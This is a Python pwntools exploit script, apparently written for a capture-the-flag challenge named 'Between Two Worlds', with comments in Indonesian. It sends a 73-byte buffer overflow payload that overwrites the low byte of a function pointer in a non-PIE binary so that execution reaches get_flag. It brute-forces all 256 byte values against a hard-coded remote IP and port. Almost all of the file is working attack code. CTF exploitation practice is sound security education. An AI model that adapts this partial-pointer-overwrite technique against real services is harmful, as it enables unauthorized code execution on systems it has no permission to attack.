#!/usr/bin/env python3
"""
Between Two Worlds - brute force low byte of Card.formatter
No-PIE binary -> default_formatter dan get_flag ada di page/text yang sama,
jadi cuma perlu overwrite byte terendah pointer (offset 72), sisanya (high bytes)
tetep utuh dari default_formatter yang udah di-set init_card.

Payload: 64 'A' (msg) + 8 byte 0 (view_count) + 1 byte guess (low byte formatter) = 73 byte
"""

from pwn import remote, context
import sys

HOST = "38.147.122.175"   # instance Between Two Worlds
PORT = 33808             # ganti kalau instance dibuat ulang

FLAG_MARKER = b"HOLOG"  # ganti sesuai format flag chall ini kalau beda
TIMEOUT = 2             # detik, buat recvall nunggu output sebelum nyerah

context.log_level = "error"  # biar output bersih, ganti "info" kalau mau debug pwntools


def try_byte(guess: int) -> bytes:
    payload = b"A" * 64          # msg[64]
    payload += b"\x00" * 8       # view_count, isi bebas
    payload += bytes([guess])    # low byte formatter pointer

    io = remote(HOST, PORT)
    try:
        io.send(payload)
        io.shutdown("send")
        data = io.recvall(timeout=TIMEOUT)
    finally:
        io.close()
    return data


def main():
    for guess in range(256):
        sys.stdout.write(f"\r[*] trying low byte 0x{guess:02x} ...".ljust(50))
        sys.stdout.flush()

        try:
            data = try_byte(guess)
        except Exception as e:
            print(f"\n[!] connection error at 0x{guess:02x}: {e}")
            continue

        if FLAG_MARKER in data:
            print(f"\n[+] FOUND at low byte 0x{guess:02x} !")
            print(data.decode(errors="replace"))
            return

        # opsional: kalau mau lihat semua output non-kosong buat debug
        # if data:
        #     print(f"\n[?] 0x{guess:02x} -> {data!r}")

    print("\n[-] gak ketemu di 256 byte. cek lagi asumsi page/high-byte-nya,")
    print("    atau default_formatter & get_flag ternyata beda page.")


if __name__ == "__main__":
    main()
